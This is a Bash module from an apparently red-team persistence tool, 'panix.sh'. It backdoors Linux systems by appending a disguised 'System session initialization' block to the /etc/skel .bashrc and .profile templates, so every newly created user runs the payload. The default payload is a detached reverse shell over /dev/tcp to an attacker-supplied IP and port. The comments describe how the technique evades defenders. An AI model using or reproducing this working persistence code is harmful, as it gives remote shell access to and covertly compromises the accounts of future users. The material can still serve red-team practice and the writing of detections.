setup_skel() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# /etc/skel/ poisoning persistence.
	#
	# Injects a payload into the skeleton directory files that serve as
	# templates for new user accounts. When useradd / adduser creates a
	# new user, it copies /etc/skel/ contents into the new home directory.
	#
	# This is a forward-looking persistence technique:
	#   - Every future user created on the system inherits the payload
	#   - Survives cleanup of existing users' dotfiles
	#   - Defenders clean ~/.bashrc, ~/.profile etc. but forget about skel
	#   - Fires when the new user opens an interactive shell
	#   - Stacks with user provisioning in cloud/container environments
	#
	# The module injects into both .bashrc (interactive non-login shells)
	# and .profile (login shells) inside /etc/skel/ to ensure coverage
	# regardless of how the new user's shell is invoked.
	#
	# Root only: /etc/skel/ is owned by root.
	#
	# Cross-distro: /etc/skel/ is universal across Linux distributions.
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_skel() {
		echo "Usage: ./panix.sh --skel [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --skel --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --skel --custom --payload 'nohup /tmp/backdoor.sh > /dev/null 2>&1 &'"
				exit 0
				;;
			--help|-h )
				usage_skel
				exit 0
				;;
			* )
				echo "Invalid option for --skel: $1"
				echo "Try './panix.sh --skel --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Root check
	# ================================================================

	if ! check_root; then
		echo "[-] Error: This technique requires root privileges."
		echo "    /etc/skel/ is owned by root."
		exit 1
	fi

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --skel --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --skel --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --skel --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --skel --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Verify /etc/skel/ exists
	# ================================================================

	local skel_dir="/etc/skel"

	if [[ ! -d "$skel_dir" ]]; then
		mkdir -p "$skel_dir"
		echo "[*] Created $skel_dir/"
	else
		echo "[*] Skeleton directory: $skel_dir/"
	fi

	# ================================================================
	# Step 2: Inject into skel dotfiles
	# ================================================================
	#
	# We inject into both .bashrc and .profile to cover:
	#   .bashrc  → interactive non-login shells (new terminal, bash)
	#   .profile → login shells (SSH, su -, console login)
	#
	# The payload is wrapped in a rate-limited function to avoid
	# firing repeatedly in rapid succession. A marker comment is
	# used for clean revert.

	local injected=0
	local marker="# PANIX_SKEL"
	local targets=(".bashrc" ".profile")

	for dotfile in "${targets[@]}"; do
		local target="${skel_dir}/${dotfile}"

		# Check if already injected
		if [[ -f "$target" ]] && grep -q "$marker" "$target" 2>/dev/null; then
			echo "[!] Already injected into $target — skipping."
			continue
		fi

		# Back up if the file exists
		if [[ -f "$target" ]]; then
			cp "$target" "${target}.panix.bak"
			echo "[*] Backed up $target"
		fi

		# Inject the payload block
		cat >> "$target" << SKEL_EOF

# System session initialization ${marker}_START
__skel_session_init() {
    local _f="/tmp/.skel_init_\$(id -u).lock"
    local _c=30
    if [ -f "\$_f" ]; then
        local _l=\$(stat -c %Y "\$_f" 2>/dev/null || echo 0)
        local _n=\$(date +%s)
        if [ \$((_n - _l)) -lt \$_c ]; then
            return 0
        fi
    fi
    touch "\$_f" 2>/dev/null
    ${payload} ${marker}
}
__skel_session_init
# ${marker}_END
SKEL_EOF

		echo "[+] Injected payload into $target"
		injected=$((injected + 1))
	done

	if [[ $injected -eq 0 ]]; then
		echo "[!] No files were modified (already injected)."
		return 0
	fi

	# ================================================================
	# Step 3: Show current skel contents
	# ================================================================

	echo ""
	echo "[*] Current /etc/skel/ contents:"
	ls -la "$skel_dir"/ 2>/dev/null | while read -r line; do
		echo "      $line"
	done

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] /etc/skel/ poisoning persistence established!"
	echo "[*] Modified files:"
	for dotfile in "${targets[@]}"; do
		[[ -f "${skel_dir}/${dotfile}" ]] && echo "      ${skel_dir}/${dotfile}"
	done
	echo ""
	echo "[*] This is a forward-looking persistence technique:"
	echo "    - Every NEW user created on this system inherits the payload"
	echo "    - useradd / adduser copies /etc/skel/ into new home directories"
	echo "    - Existing users are NOT affected (only future accounts)"
	echo "    - Survives cleanup of existing users' dotfiles"
	echo "    - Defenders typically clean ~/.bashrc but forget about /etc/skel/"
	echo ""
	echo "[*] Trigger conditions:"
	echo "    - useradd <username>"
	echo "    - adduser <username>"
	echo "    - Cloud provisioning (cloud-init user creation)"
	echo "    - Container user setup"
	echo ""
	echo "[*] The payload fires when the new user opens an interactive shell."
	echo "[*] Rate-limited to once per 30 seconds per user (lockfile per UID)."
	echo ""
	echo "[*] To test: create a test user and switch to their shell:"
	echo "    sudo useradd -m testuser"
	echo "    sudo su - testuser"
}
